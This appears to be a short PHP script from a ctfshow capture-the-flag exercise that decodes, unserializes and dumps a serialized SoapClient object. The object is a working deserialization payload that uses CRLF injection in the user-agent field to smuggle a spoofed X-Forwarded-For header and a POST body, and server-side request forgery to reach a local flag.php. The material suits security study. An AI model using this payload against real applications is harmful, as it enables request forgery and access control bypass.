<?php
$a = "O%3A10%3A%22SoapClient%22%3A5%3A%7Bs%3A3%3A%22uri%22%3Bs%3A10%3A%22127.0.0.1%2F%22%3Bs%3A8%3A%22location%22%3Bs%3A25%3A%22http%3A%2F%2F127.0.0.1%2Fflag.php%22%3Bs%3A15%3A%22_stream_context%22%3Bi%3A0%3Bs%3A11%3A%22_user_agent%22%3Bs%3A128%3A%22ctfshow%0D%0AX-Forwarded-For%3A127.0.0.1%2C127.0.0.1%0D%0AContent-Type%3Aapplication%2Fx-www-form-urlencoded%0D%0AContent-Length%3A13%0D%0A%0D%0Atoken%3Dctfshow%22%3Bs%3A13%3A%22_soap_version%22%3Bi%3A1%3B%7D";
$a = urldecode($a);
$a = unserialize($a);
// 使用var_dump查看对象内容
var_dump($a);
// 或者使用print_r
// print_r($a);
?>
